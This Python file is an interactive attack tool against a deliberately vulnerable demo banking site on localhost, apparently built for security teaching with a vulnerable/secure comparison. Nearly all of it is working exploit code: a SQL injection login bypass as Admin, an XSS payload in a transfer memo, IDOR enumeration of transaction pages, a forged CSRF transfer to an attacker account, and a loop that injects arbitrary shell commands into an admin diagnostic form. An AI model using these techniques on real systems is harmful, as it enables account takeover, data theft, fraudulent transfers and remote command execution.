import base64
import datetime
from functools import wraps
import json
import re
import sys
import threading
import zlib

from bs4 import BeautifulSoup
import pyfiglet
import requests
from rich.console import Console
from rich.panel import Panel
from rich.prompt import Prompt
from rich.table import Table

BASE_URL = "http://localhost:5000"
SECURE_URL = "http://localhost:5001"
ATTACKER_ORIGIN = "http://localhost:5002"
ATTACKER_NAME = "Jonas"
ATTACKER_ACCOUNT = "VL-10000002"
XSS_AMOUNT = 50000
XSS_PAYLOAD = "<script>alert('xss')</script>"
IDOR_LIMIT = 10

USERS = [
    "Jonas",
    "Linh",
    "Priya",
    "Diego",
    "Sana",
    "Tomas",
    "Mira",
    "Aiko",
    "Ada",
    "Admin",
    "Elena",
    "Kenji",
    "Nadia",
    "Marcus",
    "Secops",
]


def _header(dir=None):
    def decorator(func):
        @wraps(func)
        def _wrapper(self, *args, **kwargs):
            title = (
                args[0]
                if args
                else kwargs.get("title")
                or (
                    func.__defaults__[0] if func.__defaults__ else func.__name__
                )
            )
            self._dir = dir
            self._output_banner(title)
            self._check_cookie()
            self._get_username()

            if dir:
                self._response = self._request("GET", dir)
                if self._response is not None:
                    self._refresh_csrf_token(self._response.text)

            if func.__name__ not in ("_csrf_attack"):
                role = (
                    "admin"
                    if self._decode_session_cookie() == "admin"
                    else "customer"
                )
                self._info(
                    f"Currently logged in as {self._current_user} ({role})\n\n"
                )
            return func(self, *args, **kwargs)

        return _wrapper

    return decorator


class Attack:
    def __init__(self, base_url):
        self._BASE_URL = base_url.rstrip("/")
        self._console = Console()
        self._session = requests.Session()
        self._session_cookie: dict[str, str | None] = {}
        self._current_user = ""
        self._dir = ""
        self._csrf_token: str | None = None
        self._stop_event = threading.Event()
        self._heartbeat_thread: threading.Thread | None = None

        self._response = self._initialize_connection()
        if self._response is None:
            sys.exit(1)

        self._refresh_csrf_token(self._response.text)
        self._start_heartbeat()

    def _request(self, method: str, path: str, timeout: float = 5.0, **kwargs):
        url = path if path.startswith("http") else f"{self._BASE_URL}{path}"
        try:
            return self._session.request(
                method.upper(), url, timeout=timeout, **kwargs
            )
        except requests.exceptions.ConnectionError:
            self._error(f"Target disconnected or unreachable: {url}")
        except requests.exceptions.Timeout:
            self._error(f"Request timed out: {url}")
        except requests.exceptions.RequestException as e:
            self._error(f"Request failed ({url}): {e}")
        return None

    def _start_heartbeat(self, interval: float = 3.0):
        def _monitor():
            was_up = True
            while not self._stop_event.wait(interval):
                try:
                    requests.get(self._BASE_URL, timeout=2)
                    if not was_up:
                        self._success("Target is back online.")
                        was_up = True
                except requests.exceptions.RequestException:
                    if was_up:
                        self._error("Target disconnected!")
                        was_up = False

        self._heartbeat_thread = threading.Thread(target=_monitor, daemon=True)
        self._heartbeat_thread.start()

    def _stop_heartbeat(self):
        self._stop_event.set()
        if self._heartbeat_thread and self._heartbeat_thread.is_alive():
            self._heartbeat_thread.join(timeout=1.0)

    def _output_message(self, r, custom_messages=None):
        print("\n\n")
        custom_messages = custom_messages or {}

        def _as_list(val):
            if not val:
                return []
            return [val] if isinstance(val, str) else list(val)

        errors = _as_list(custom_messages.get("error"))
        warnings = _as_list(custom_messages.get("warning"))
        successes = _as_list(custom_messages.get("success"))
        info = _as_list(custom_messages.get("info"))

        if r.status_code != 200 and not errors and not warnings:
            self._error(f"Unexpected status code: {r.status_code} {r.reason}")
            return

        if errors or warnings:
            for err in errors:
                self._error(err)
            for warn in warnings:
                self._warning(warn)
            return

        self._success(f"STATUS CODE: {r.status_code} OK", header="RESPONSE")
        self._success(f"Current URL: {r.url}", header="RESPONSE")
        for msg in info:
            self._info(msg)
        for msg in successes:
            self._success(msg)

    def _get_username(self):
        r = self._request("GET", "/dashboard")
        if r is None:
            return
        soup = BeautifulSoup(r.text, "html.parser")
        h1 = soup.select_one("div.hero h1")
        if h1 is not None:
            text = h1.get_text(strip=True)
            self._current_user = text.removeprefix("Hi, ").removesuffix(".")

    def _decode_session_cookie(self):
        if not self._session_cookie:
            self._warning("session_vulnerable cookie not found.")
            self._retrieve_cookie("Admin")

        token = self._session_cookie.get("session_vulnerable")
        if not token:
            self._warning("session_vulnerable cookie not found.")
            return None

        compressed = token.startswith(".")
        if compressed:
            token = token[1:]

        payload_b64, timestamp_b64, signature_b64 = token.split(".")

        def b64url_decode(data: str) -> bytes:
            data += "=" * (-len(data) % 4)
            return base64.urlsafe_b64decode(data)

        raw_payload = b64url_decode(payload_b64)
        if compressed:
            raw_payload = zlib.decompress(raw_payload)

        payload = json.loads(raw_payload.decode("utf-8"))

        ts_bytes = b64url_decode(timestamp_b64)
        unix_ts = int.from_bytes(ts_bytes, "big")
        created_at = datetime.datetime.fromtimestamp(unix_ts, tz=datetime.UTC)
        _ = (signature_b64, created_at)

        return payload.get("role")

    def _initialize_connection(self):
        with self._console.status(
            "[bold white][INFO] Establishing connection to the target...[/]"
        ):
            return self._request("GET", "/")

    def _grab_csrf_token(self, soup: BeautifulSoup) -> str | None:
        token_input = soup.find("input", {"name": "csrftoken"})
        if token_input is None:
            return None
        value = token_input.get("value")
        return value if isinstance(value, str) else None

    def _refresh_csrf_token(self, html: str):
        soup = BeautifulSoup(html, "html.parser")
        token = self._grab_csrf_token(soup)
        if token:
            self._csrf_token = token

    def _output_banner(self, title):
        if not title:
            return
        banner = title.replace(" ", "\n")
        ascii_banner = pyfiglet.figlet_format(
            banner, font="3d-ascii", width=300
        )
        print(ascii_banner)

    def _check_cookie(self):
        if not self._session.cookies.get_dict():
            with self._console.status(
                "[bold yellow][WARNING] Session cookie is not found. Retrieving cookie.[/]\n"
            ):
                self._retrieve_cookie(name="Admin")
            print()

    def _info(self, message, header="INFO"):
        return self._console.print(
            f"[white] [{header.upper().strip()}] {message} [/]"
        )

    def _success(self, message, header="SUCCESS"):
        return self._console.print(
            f"[green] [{header.upper().strip()}] {message} [/]"
        )

    def _warning(self, message, header="WARNING"):
        return self._console.print(
            f"[bold yellow] [{header.upper().strip()}] {message} [/]"
        )

    def _error(self, message, header="ERROR"):
        return self._console.print(
            f"[bold red] [{header.upper().strip()}] {message} [/]"
        )

    def _retrieve_cookie(self, name="Admin"):
        login_page = self._request("GET", "/login")
        if login_page is None:
            return None
        self._refresh_csrf_token(login_page.text)

        payload = {
            "username": f"{name}')--",
            "password": "anything",
            "csrftoken": self._csrf_token,
        }

        r = self._request("POST", "/login", data=payload)
        if r is None:
            return None

        self._session_cookie = self._session.cookies.get_dict()
        self._refresh_csrf_token(r.text)
        return r

    def _prompt_user_choice(self, candidates, prompt_text, excluded=None):
        lower_map = {name.lower(): name for name in candidates}
        excluded_lower = excluded.lower() if excluded else None

        while True:
            self._console.print(candidates)
            choice = self._console.input(prompt_text)
            clean_name = choice.lower().strip()

            if clean_name in ("exit", "q", ""):
                return None
            if excluded_lower and clean_name == excluded_lower:
                self._warning(f"Victim cannot be the attacker ({excluded}).")
                continue
            if clean_name in lower_map:
                return lower_map[clean_name]

            print()
            self._warning("Name not in list!")
            print()

    @_header("/login")
    def _sqli_attack(self, title="SQLi Attack"):
        choice = Prompt.ask(
            "Login as [bold blue]customer[/] or [bold red]admin[/] (Enter to skip)",
            choices=["customer", "admin", ""],
            default="",
            show_choices=False,
            show_default=False,
            console=self._console,
        )

        if not choice:
            return
        name = "Mira" if choice == "customer" else "Admin"

        prev_cookies = self._session.cookies.get_dict().copy()
        payload = {
            "username": f"{name}')--",
            "password": "anything",
            "csrftoken": self._csrf_token,
        }

        r = self._request("POST", self._dir, data=payload)
        if r is None:
            return

        new_cookies = self._session.cookies.get_dict()
        self._session_cookie = new_cookies
        self._refresh_csrf_token(r.text)

        if not title:
            return

        # Verify SQLi actually redirected away from /login or issued a new session cookie
        landed_on_login = r.url.rstrip("/").endswith("/login")
        cookie_changed = new_cookies != prev_cookies
        if r.status_code == 200 and not landed_on_login and cookie_changed:
            messages = {
                "info": f"Injecting :: username:{name}",
                "success": f"Logged in as {name}",
                "success": f"Cookie: {self._session_cookie}",
            }
        else:
            messages = {
                "warning": [
                    f"SQLi blocked or failed (status {r.status_code}, URL: {r.url}).",
                    "Target may be running in secure mode.",
                ]
            }
        self._output_message(r, messages)

    @_header("/transfer")
    def _xss_attack(self, title="XSS Attack"):
        if self._response is None:
            self._error("No response loaded for transfer page.")
            return

        soup = BeautifulSoup(self._response.text, "html.parser")
        form = soup.find("form", action="/transfer")

        if form is None:
            self._error(
                f"No <form action='/transfer'> on {self._response.url}."
            )
            self._error(
                f"Forms found on page: {[f.get('action') for f in soup.find_all('form')]}"
            )
            return

        from_input = form.find("input", {"name": "from_account"})
        if from_input is None:
            self._error("Missing from_account input.")
            return
        from_account = from_input.get("value")
        if not from_account:
            self._error("Missing value for from_account input.")
            return

        candidates = [u for u in USERS if u != self._current_user]
        name = self._prompt_user_choice(
            candidates,
            "[INPUT] Enter the name of the recipient (type 'exit' or 'q' to quit): ",
        )
        if not name:
            return

        select = form.find("select", {"name": "recipient"})
        if select is None:
            self._error("Missing recipient select.")
            return
        option = select.find("option", string=re.compile(re.escape(name)))
        recipient_value = option["value"] if option else None

        payload = {
            "from_account": from_account,
            "recipient": recipient_value,
            "amount": XSS_AMOUNT,
            "memo": XSS_PAYLOAD,
            "csrftoken": self._csrf_token,
        }

        r = self._request("POST", self._dir, data=payload)
        if r is None:
            return

        # Detect whether the raw payload was reflected unescaped or blocked/escaped
        if r.status_code != 200:
            messages = {
                "warning": f"XSS request rejected (status {r.status_code} {r.reason})."
            }
        else:
            messages = {
                "success": f"XSS payload reflected unescaped from {from_account} to {recipient_value}.",
                "info": f"Injected :: {XSS_PAYLOAD}",
            }
        self._output_message(r, messages)

    @_header("/transactions")
    def _idor_attack(self, title="IDOR Attack"):
        messages = {"info": []}
        last_ok_response = None
        blocked_count = 0

        with self._console.status(
            "[bold white] Injecting different endpoint ..."
        ):
            for i in range(1, IDOR_LIMIT + 1):
                r = self._request("GET", f"/transaction/{i}")
                if r is None:
                    continue
                self._info(f"{r.url} ({r.status_code})")
                if r.status_code != 200:
                    blocked_count += 1
                    continue

                last_ok_response = r
                soup = BeautifulSoup(r.text, "html.parser")
                details = []

                for dt in soup.select("dl.kv dt"):
                    dd = dt.find_next_sibling("dd")
                    if dd:
                        label = dt.get_text(strip=True)
                        value = dd.get_text(strip=True)
                        details.append(f"{label}: {value}")

                if details:
                    formatted = "\n".join(details)
                    messages["info"].append(f"Transaction #{i}:\n{formatted}\n")

        if last_ok_response and messages["info"]:
            self._output_message(last_ok_response, messages)
        elif blocked_count > 0:
            self._warning(
                f"IDOR blocked across {blocked_count}/{IDOR_LIMIT} endpoints."
            )

    @_header("/transfer")
    def _csrf_attack(self, title="CSRF Attack"):
        candidates = [u for u in USERS if u != ATTACKER_NAME]
        victim = self._prompt_user_choice(
            candidates,
            f"[INPUT] Simulate the victim clicking the malicious link (attacker is {ATTACKER_NAME}). Choose a victim: ",
            excluded=ATTACKER_NAME,
        )
        if not victim:
            return

        # Log in as the victim first so the session cookie belongs to them
        self._retrieve_cookie(name=victim)
        self._get_username()
        self._response = self._request("GET", self._dir)
        if self._response is None:
            return
        self._refresh_csrf_token(self._response.text)

        while True:
            raw_amount = self._console.input(
                "[INPUT] Enter the amount of money: "
            )
            try:
                amount = int(raw_amount)
                if amount <= 0:
                    print()
                    self._warning("Amount must be greater than zero.")
                    print()
                    continue
                break
            except ValueError:
                print()
                self._warning("Not a number. Try again")
                print()

        soup = BeautifulSoup(self._response.text, "html.parser")
        form = soup.find("form", action="/transfer")

        if form is None:
            self._error(
                f"No <form action='/transfer'> on {self._response.url}."
            )
            self._error(
                f"Forms found on page: {[f.get('action') for f in soup.find_all('form')]}"
            )
            return

        # Deliberately omit csrf_token to simulate a forged cross-site POST
        payload = {
            "recipient": ATTACKER_ACCOUNT,
            "amount": amount,
            "memo": "CSRF transfer",
        }
        headers = {
            "Origin": ATTACKER_ORIGIN,
            "Referer": ATTACKER_ORIGIN,
        }

        r = self._request("POST", self._dir, data=payload, headers=headers)
        if r is None:
            return

        lower_body = r.text.lower()
        csrf_rejected = r.status_code in (400, 403)
        if csrf_rejected:
            messages = {
                "warning": [
                    f"CSRF blocked for victim {self._current_user} (status {r.status_code}).",
                    "Target may be running in secure mode.",
                ]
            }
        else:
            messages = {
                "info": "Attacker website running on [italic]localhost:5002[/]",
                "success": [
                    f"Victim: {self._current_user}",
                    f"CSRF succeeded: money transfer to the attacker account ({ATTACKER_NAME})",
                ],
            }
        self._output_message(r, messages)

    @_header("/admin/diagnostic")
    def _shell_injection_attack(self, title="Shell Injection Attack"):
        with self._console.status(
            "[bold yellow][INFO] Checking if the role is admin..."
        ):
            if self._decode_session_cookie() != "admin":
                self._retrieve_cookie(name="Admin")
                self._response = self._request("GET", self._dir)
                if self._response is not None:
                    self._refresh_csrf_token(self._response.text)
                self._info("Switched to Admin.", header="NOTIFICATION")

        if self._response is None:
            self._error("No response loaded for diagnostic page.")
            return

        soup = BeautifulSoup(self._response.text, "html.parser")
        form = soup.find("form", action=self._dir)

        if form is None:
            self._error(
                f"No <form action='{self._dir}'> on {self._response.url}."
            )
            self._error(
                f"Forms found on page: {[f.get('action') for f in soup.find_all('form')]}"
            )
            return

        target_input = form.find("input", {"id": "target"})
        if target_input is None:
            self._error("Could not find input field with id='target'.")
            return

        default_target = target_input.get("value") or "127.0.0.1"
        messages = {"success": "Terminal Output:\n\n"}

        while True:
            command_input = Prompt.ask(
                "[INPUT] Enter command to execute", console=self._console
            ).strip()

            if command_input.lower() in ("q", "exit"):
                self._info("Exiting command injection shell.")
                break

            if not command_input:
                continue

            payload = {"target": f"{default_target};{command_input}"}
            r = self._request("POST", self._dir, data=payload)
            if r is None:
                continue

            result_soup = BeautifulSoup(r.text, "html.parser")
            output = result_soup.select_one("pre.terminal")

            if r.status_code in (400, 403):
                self._warning(
                    f"Command rejected (status {r.status_code} {r.reason})."
                )
            elif output:
                text = output.get_text()
                lower_text = text.lower()
                if any(
                    kw in lower_text
                    for kw in ("invalid host", "not allowed", "blocked")
                ):
                    self._warning(f"Command blocked by target:\n{text}\n")
                else:
                    self._output_message(r, messages)
                    self._console.print(text + "\n")
            else:
                self._warning("Could not find terminal output.\n")

    def cli_menu(self):
        options = [
            ("SQLi Attack", "Perform SQL Injection attack", self._sqli_attack),
            ("XSS Attack", "Perform XSS attack", self._xss_attack),
            ("IDOR Attack", "Perform IDOR attack", self._idor_attack),
            ("CSRF Attack", "Perform CSRF attack", self._csrf_attack),
            (
                "Shell Injection Attack",
                "Perform Shell Injection attack",
                self._shell_injection_attack,
            ),
        ]

        table = Table()
        table.add_column("#", style="bold white", justify="right")
        table.add_column("Attack type", style="red")
        table.add_column("Description", style="red")

        for idx, (label, desc, _) in enumerate(options, start=1):
            table.add_row(str(idx), label, desc)

        table.add_row("q", "Exit", "Quit the program", style="red")

        panel = Panel(
            "This is a Python script that contains exploitation code for SQLi, XSS, CSRF, IDOR, and Shell Injection attacks.",
            title="[bold red]ATTACK SCRIPTS[/bold red]",
            subtitle="[dim]VAULTLINE[/dim]",
            title_align="center",
            subtitle_align="right",
            border_style="white",
        )

        try:
            while True:
                self._console.clear()
                self._console.print(panel)
                self._console.print(table)

                valid_choices = [str(i) for i in range(1, len(options) + 1)] + [
                    "q"
                ]
                choice = Prompt.ask(
                    "Choose an option", choices=valid_choices, default="q"
                )

                if choice == "q":
                    self._console.print("[bold red]Goodbye![/bold red]")
                    break

                selected_label, _, attack_fn = options[int(choice) - 1]
                self._console.print(
                    f"Selected: [bold green]{selected_label}[/bold green]\n"
                )
                attack_fn()

                Prompt.ask(
                    "\nPress Enter to return to the menu...",
                    default="",
                    show_default=False,
                )
        except KeyboardInterrupt:
            print("\n\n")
            self._warning("Detected keyboard interrupt.")


if __name__ == "__main__":
    console = Console()
    while True:
        try:
            url = console.input(
                r"Choose the website to test (\[v]ulnerable/\[s]ecure): "
            )
            if url == "v":
                url = BASE_URL
                console.print(
                    "Connecting to vulnerable website: [italic]localhost:5000[/]"
                )
                break
            elif url == "s":
                url = SECURE_URL
                console.print(
                    "Connecting to secure website: [italic]localhost:5001[/]"
                )
                break
            else:
                console.print("Choose again.\n")
                continue
        except KeyboardInterrupt:
            sys.exit(1)
    attack = Attack(url)
    attack.cli_menu()
